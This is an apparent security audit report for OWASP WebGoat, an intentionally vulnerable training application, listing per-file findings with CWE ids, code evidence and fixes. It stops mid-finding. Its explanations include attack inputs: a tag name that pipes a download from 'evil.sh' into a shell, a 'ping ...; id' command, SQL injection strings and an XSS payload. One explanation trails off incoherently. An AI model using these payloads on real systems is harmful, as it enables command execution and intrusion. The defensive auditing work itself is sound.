
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [MEDIUM] Shell script injection via untrusted `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25` (also lines 26, 27, 30, 117, 124)
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
```
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is attacker-influenced data (the pushed tag name) interpolated directly into a `run:` shell script with `${{ }}` expansion, which performs raw text substitution before the shell parses it. Git tag names may contain shell metacharacters such as `;`, `|`, `&`, `$` (only `~^:?*[\`, spaces and `..`/`@{` are forbidden). A user with write access who pushes a tag like `v1;curl http://evil.sh|sh` achieves arbitrary command execution inside the workflow runner. The workflow runs with `contents: write` and uses `GITHUB_TOKEN`, so the injected commands can push commits/tags to the repo, tamper with the Docker images published to DockerHub (secrets are available to the job), and exfiltrate repository secrets (e.g. `DOCKERHUB_TOKEN`). Fix by routing the value through the environment, e.g. `echo "WEBGOAT_TAG_VERSION=$GITHUB_REF_NAME" >> $GITHUB_ENV` and referencing the env var, never `${{ }}` inside `run:` scripts.

### [LOW] Outdated third-party GitHub Actions pinned to mutable major tags
- **File**: `.github/workflows/release.yml:113` and `.github/workflows/release.yml:121`
- **CWE**: CWE-1357 (Reliance on Software-Defined Behavior / supply-chain weakness)
- **Evidence**:
```
uses: devops-infra/action-commit-push@v1.5.0
```
```
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These third-party community actions receive a `GITHUB_TOKEN` with `contents: write` and `pull-requests: write`, and are pinned to a mutable tag (not a full commit SHA), so a compromised or hijacked action repository could publish a malicious update that the workflow would silently pick up. Because this workflow executes on tag pushes and holds write permissions, a supply-chain compromise here yields direct repository write access. Mitigate by pinning to immutable commit SHAs.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (known RCE/deserialization CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the security hardening introduced in 1.4.18 and is affected by numerous critical CVEs (e.g. CVE-2021-21344, CVE-2021-29505, CVE-2021-39139–39154) allowing arbitrary code execution via crafted XML deserialization. Any lesson or controller that unmarshals user-controlled XML with this version is remotely exploitable. Upgrade to XStream ≥ 1.4.20 and configure the security framework with an explicit allow-list.

### [MEDIUM] Vulnerable/outdated dependency: jjwt 0.9.1
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
  <version>${jjwt.version}</version>
</dependency>
```
- **Explanation**: jjwt 0.9.1 is a 2018 release that only supports weak HMAC defaults and lacks the hardening of 0.10+/0.11+ (which split artifacts and fixed signature-validation pitfalls). The `jjwt` 0.9.1 `parse` API is susceptible to misuse allowing token forgery when algorithm confusion occurs, and the version is flagged by SCA tools for known issues. Used by the JWT lessons, this ships an insecure JWT library in the runtime classpath. Migrate to jjwt 0.12.x (`jjwt-api`/`jjwt-impl`/`jjwt-jackson`).

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```
if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
    && taskAction.length() < 22) {
  log.info("about to execute: {}", taskAction);
  try {
    Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes `taskAction` via `Runtime.getRuntime().exec()` inside `readObject()`, so any attacker who can supply a serialized instance (e.g., via an endpoint accepting Java serialized data, or a gadget chain using this class) achieves arbitrary command execution during deserialization. The guard is trivially bypassable: any command string of length < 22 that starts with `sleep` or `ping` runs — e.g., `ping -c1 evil.com; id` (19 chars) — and since `exec` splits on whitespace, commands like `ping sh -c id` or `sleep` variants can spawn arbitrary processes. An attacker can also chain this as a gadget in a broader deserialization exploit. Impact: remote code execution on the server.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored/compared without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-98`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. An attacker with read access to the user database (SQL injection in a lesson, backup leak, etc.) obtains every user's credentials directly, enabling account takeover and credential reuse attacks.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: All state-changing requests (lesson submissions, admin actions, registration) can be forged cross-site. An attacker can submit a malicious page causing a logged-in victim's browser to perform authenticated POSTs (e.g., admin actions under `/service/admin/**`), executing actions with the victim's session.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disables Spring Security's default headers (X-Content-Type-Options, X-Frame-Options/CSP frame-ancestors, cache control, HSTS). This enables clickjacking via framing, MIME-sniffing attacks, and caching of sensitive authenticated pages by browsers/proxies, amplifying the impact of any XSS in the application.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
"/actuator/**")
.permitAll()
```
- **Explanation**: All actuator endpoints are publicly accessible. Depending on enabled endpoints, `/actuator/env`, `/actuator/heapdump`, `/actuator/beans` etc. can leak configuration secrets, environment variables, and internal details, aiding further compromise.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: global mail deletion and unauthenticated mail spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60-71`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}

@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: `sendEmail` accepts a fully attacker-controlled `Email` object including the `recipient` (and `sender`) fields, so any authenticated (or anonymous, if the route is not secured) user can forge mail addressed to any other user. Lesson flows that rely on received email for verification (e.g., password-reset / click-a-link exercises) can be bypassed or spoofed. Worse, `deleteAllMail` calls `mailboxRepository.deleteAll()` — deleting mail for *all* users in the entire database — with no ownership check and no scoping to the current user's mailbox. A single request from any user destroys every other user's mailbox contents (denial of service / tampering). Deletion should be scoped to `Authentication#getName` and mail sending should enforce server-side sender/recipient authorization.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in dynamic schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. Since `addUser()` accepts arbitrary usernames, an attacker can register a username containing double quotes and SQL (e.g., `foo" authorization dba; <attacker SQL>; --`) to execute arbitrary SQL statements against the database with elevated privileges (the schema is created `authorization dba`), leading to data exfiltration or destruction. Schema identifiers cannot be parameterized with `?`, but the username should be strictly validated/escaped before use.

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder) and reset without verification
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted unhashed; anyone with read access to the user table (or via the SQL injection above) obtains all credentials. Additionally, `resetPassword` performs no verification of the requester's identity or ownership of the account — if this method is reachable with a caller-supplied username (e.g., from a password-reset flow), an attacker can take over any account by resetting its password.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via security-question verification ignoring user identity and answer keys
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The verification logic has two flaws that allow an attacker to bypass the security-question check entirely:
  1. The `userId` parameter is never used — the answers are always checked against the hardcoded `verifyUserId` store, and no binding between the account being verified and the submitted answers exists (broken access control / missing user context, CWE-287/CWE-639).
  2. The `containsKey` guards make the answer checks optional: any submitted key other than `secQuestion0`/`secQuestion1` is not validated. Since only the *count* of submitted entries must equal 2, an attacker can submit e.g. `secQuestion2=anything&secQuestion3=anything` and `verifyAccount()` returns `true`, granting account access (e.g. password reset) without knowing any security answers. Additionally, `null` values (e.g. `secQuestion0=null&secQuestion1=null`) pass because the `.equals` comparison short-circuits only when `containsKey` is true with a value that mismatches — a `null` value makes `get(...)` return `null` and the negated equals still triggers... but submitting arbitrary keys with arbitrary values always succeeds.

Impact: full account-verification bypass, enabling unauthorized account takeover through the recovery flow.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login allowing authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Despite using `PreparedStatement`, the SQL query is built by string concatenation of user-controlled request parameters, so the prepared statement provides no protection. The `username_login` parameter is constrained to the literal value `Larry` by the check on line 39, but `password_login` is fully attacker-controlled. An attacker submits `username_login=Larry&password_login=' OR '1'='1` (or `' OR 1=1 --`), producing `... where userid = 'Larry' and password = '' OR '1'='1'` which always matches, bypassing authentication. On success the endpoint returns the challenge flag (line 53), so the impact is complete authentication bypass and disclosure of the secret flag. Fix by binding `username_login` and `password_login` as parameters (`?`) via `setString`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent (e=3) allowed in key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  ...
new RSAKeyGenParameterSpec(
    2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: Key generation randomly selects small public exponents such as 3 or 5. Small exponents without proper padding protections (and with signatures produced via raw PKCS#1 v1.5 over attacker-influenced inputs in a challenge flow) increase exposure to low-exponent attacks, signature forgery via cube-root attacks on improperly padded values, and fault/lattice attacks against keys using very small e. Best practice is to fix e = 65537 (`RSAKeyGenParameterSpec.F4`) exclusively, which the commented-out `keyPairGenerator.initialize(2048)` (line 44) would have done.

### [LOW] Signature material written to logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The computed RSA signature (and, at line 103, the verification result tied to user-supplied signature data) is logged at INFO level. Signatures over security-relevant values that end up in shared or centralized logs can be replayed by anyone with log access, undermining the non-repudiation/anti-replay purpose of the signature scheme. Sensitive cryptographic material should not be logged.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken MD5 hash for secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is cryptographically broken (fast, collision-prone, unsuitable for password/secret hashing). The secrets are hashed unsalted with a single fast digest, so any attacker who obtains the hash (returned verbatim to the client on line 46) can trivially recover the plaintext — the secrets come from a fixed dictionary of 5 common passwords, crackable in seconds via rainbow tables or brute force. The hash is exposed to the user, making the "secret" recoverable directly.

### [LOW] Hardcoded weak secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The "secrets" are a hardcoded list of the most common dictionary passwords. Combined with the hash being returned to the client, an attacker can precompute hashes of all 5 values and recover the session secret offline without any brute-forcing. (Note: this is intentional for the WebGoat lesson, but the weakness is concretely present in the code.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed to the client via HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The `GET /crypto/signing/getprivate` endpoint returns the PEM-encoded RSA private key, and it is also stored in plaintext in the HTTP session. Any party who can obtain the victim's session cookie (e.g., via session fixation, XSS, or a network attacker if TLS is not enforced) can fetch the victim's private key. In this lesson the key is deliberately handed to the user, but as written the endpoint requires no explicit authorization and exposes a signing key over an unauthenticated-to-key-sensitivity interface. If this pattern were reused with a server-side or shared key instead of a per-session generated one, it would result in full key compromise. Recommendation: never expose private key material via HTTP; keep it server-side and only expose the public key.

Note: this file is part of OWASP WebGoat, where the exposure is an intentional part of the lesson; in a production codebase this would be a direct key-disclosure vulnerability.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of Attacker-Controlled Data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The user-supplied `token` request parameter is Base64-decoded and passed directly to native Java `ObjectInputStream.readObject()` with no deserialization filter (no `ObjectInputFilter` / `resolveClass` whitelist). Any gadget class on the application classpath can be triggered — including `org.dummy.insecure.framework.VulnerableTaskHolder`, which executes its `task` field as an OS command upon deserialization. An attacker can craft a serialized `VulnerableTaskHolder` payload (e.g., with `sleep` to pass the 3000–7000 ms timing check, or arbitrary commands) and POST it to `/InsecureDeserialization/task` to achieve unauthenticated remote code execution on the server. The `instanceof` check at line 46 occurs *after* `readObject()` has already executed the gadget's `readObject()`/constructor logic, so it provides no protection.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

This file is intentionally vulnerable (WebGoat lesson), but it does contain real exploitable weaknesses:

### [HIGH] Predictable, sequential session IDs using non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-340 (Predictable from Observable State) / CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated as an incrementing counter seeded once with `java.util.Random` (not `SecureRandom`) concatenated with the current epoch millisecond. An attacker who observes one or more of their own session IDs can deduce the seed, the counter increment, and the timestamp format, then predict valid session IDs of other users and hijack their sessions (the `authenticate()` method at line 40-44 grants authenticated access to any ID present in the shared queue).

### [HIGH] Probabilistic authentication — unauthenticated users auto-authenticated
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:28,50,55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
...
authorizedUserAutoLogin();
...
protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
        Authentication authentication = AUTHENTICATION_SUPPLIER.get();
        authentication.setAuthenticated(true);
        addSession(authentication.getId());
    }
}
```
- **Explanation**: Authentication decisions are made by a random coin flip: on every request without a valid session ID, there is a 25% chance the attacker is automatically issued a fully authenticated session with no credentials. An attacker can trivially obtain an authenticated session by sending a handful of requests. Authentication must never depend on randomness.


## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – unauthorized modification of other users' profiles
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an attacker-supplied `userId` path parameter and a JSON body containing `userId`, `color`, and `role`, and applies the submitted `color` and `role` to that profile without verifying that the `userId` matches the authenticated user (`authUserId`). Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including changing their `role` (a privilege escalation vector). Impact: broken access control allowing horizontal privilege escalation and unauthorized data tampering. Mitigation: enforce server-side authorization that the target `userId` belongs to (or may be administered by) the currently authenticated user, and never trust role/color values supplied in the request body without an authorization check.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing horizontal access control on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and constructs a `UserProfile` for it without verifying that the requesting user is authorized to view that profile (the code comment itself acknowledges the missing check). Any authenticated user who has session state `idor-authenticated-as = tom` can enumerate arbitrary user IDs (e.g., `/IDOR/profile/2342388`) and retrieve another user's profile data via the `output` field. Impact: unauthorized disclosure of other users' personal information (broken object-level authorization).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and user password in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HS512 signing key and the login password are hardcoded in the source. Anyone with access to the code (or the shipped artifact) can forge arbitrary JWTs signed with `JWT_PASSWORD` — e.g., a token with `"user": "Tom"` and `"admin": "true"` — fully bypassing authentication on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. The hardcoded login password also lets anyone obtain valid token pairs from `/JWT/refresh/login`.

### [HIGH] Expired JWTs accepted for refresh-token exchange
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: The `newToken` endpoint catches `ExpiredJwtException` and proceeds using the claims of the expired token instead of rejecting it. An attacker holding a stolen/expired access token (plus a valid refresh token) can still mint a fresh, valid access token, defeating token expiration entirely. Additionally, the user identity is taken solely from the token's `user` claim, so a forged or manipulated expired token (e.g., signed with the hardcoded key above) lets the attacker mint tokens for any user, including Tom.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded weak JWT signing secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is one of five hardcoded dictionary words (only base64-encoded, which adds no security). An attacker can forge arbitrary JWTs — including any `username` claim, bypassing the check at line 70 — by brute-forcing the tiny keyspace (5 candidates) and re-signing a token offline. The token from `/JWT/secret/gettoken` conveniently leaks a valid signed sample, making the key recoverable with a dictionary attack. Impact: full authentication/authorization bypass at the `login` endpoint.

### [LOW] Reflected exception message in failed attack result
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```
return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from token parsing is returned to the client. Cryptographic/library exception details (e.g., differing error messages for bad signature vs. malformed token) can act as an error oracle, helping an attacker distinguish failure modes and accelerate key-guessing or token-manipulation attacks.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:56
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly visible constant (Base64 of the dictionary word "victory"). Anyone with source access (or the ability to brute-force the weak key) can forge arbitrary JWTs. Since `resetVotes` (line 202) trusts the `admin` claim from the token, an attacker can craft a token with `admin: true` to reset votes, or forge any `user` claim to impersonate valid users. Impact: complete bypass of the token-based authorization on all three endpoints.

### [MEDIUM] JWT cookie lacks HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:120-121
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The session token cookie is set without `HttpOnly` or `Secure`, so it is readable by JavaScript (enabling theft via XSS) and transmittable over plain HTTP, allowing interception.

### [LOW] JWT tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:112-119
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
...
    .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
    .compact();
```
- **Explanation**: No `exp` claim is set (the `iat` is oddly set 10 days in the future), so tokens remain valid indefinitely. A stolen token cannot be invalidated and grants permanent access to the voting endpoints.

### [LOW] Substring-based user validation allows unintended user matches
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:111
- **CWE**: CWE-285
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the concatenated string `"TomJerrySylvester"`, and `String.contains` performs a substring match rather than checking against a set of exact usernames. A login with `user=om` or `user=err` passes as a "valid user", issuing a token for a non-existent account and granting user-level access (e.g., voting at line 180 uses the same flawed check).

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via JWT `kid` header in signing key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header (the token is supplied by the user in the `token` request parameter) and is concatenated into a SQL query without parameterization. An attacker can craft a token whose `kid` contains SQL such as `' UNION SELECT '<base64-key>' FROM jwt_keys WHERE id='` to control which key the parser uses to verify the signature. By supplying a `kid` that resolves to a key they know (e.g., via UNION selecting a known value or an empty result set causing specific jjwt behavior), or by using `kid` values that make signature verification succeed with a key of their choosing, the attacker can forge a validly signed JWT with `username: Tom` and pass the check at line 95, deleting votes / impersonating Tom. Additionally, the SQL error message is reflected back to the user at line 88 (`output(errorMessage[0])`), enabling SQL-injection-based data exfiltration (e.g., extracting the real signing key via UNION + error output). Impact: authentication bypass via forged JWT. The fix is to use a `PreparedStatement` with a bound parameter and to validate/allowlist the `kid` format.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated admin password is logged at INFO level, merely Base64-encoded (trivially reversible, not hashing or encryption). Anyone with read access to the application logs — log aggregation systems, support staff, an attacker who achieves log bleeding via the related log-spoofing lesson — can recover the Admin password and pass the credential check at line 43, defeating the intended access control. Secrets should never be logged in reversible form.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via insufficient output encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:25-34`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
...
return success(this).output(username).build();
```
- **Explanation**: User-supplied `username` is reflected back in the `output` of the `AttackResult`. The only sanitization is a blocklist check for the literal strings `<p>` and `<div>`, which is trivially bypassed with any other HTML/script payload (e.g. `<img src=x onerror=alert(1)>` or `<script>`), since the value is inserted into HTML rendered in the browser. An attacker can craft a link (or exploit the lesson's log-viewing flow) that causes arbitrary JavaScript execution in the victim's session — reflected XSS. Proper output encoding (e.g. OWASP Java Encoder / `HtmlUtils.htmlEscape`) or a strict allowlist is required instead of a tag blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Exposure of password-derived hash via predictable salt and public getter (insecure credential storage)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18-38`
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information) / CWE-759 (Use of a One-Way Hash without a Salt... static predictable salt)
- **Evidence**:
```
  private String userHash;
...
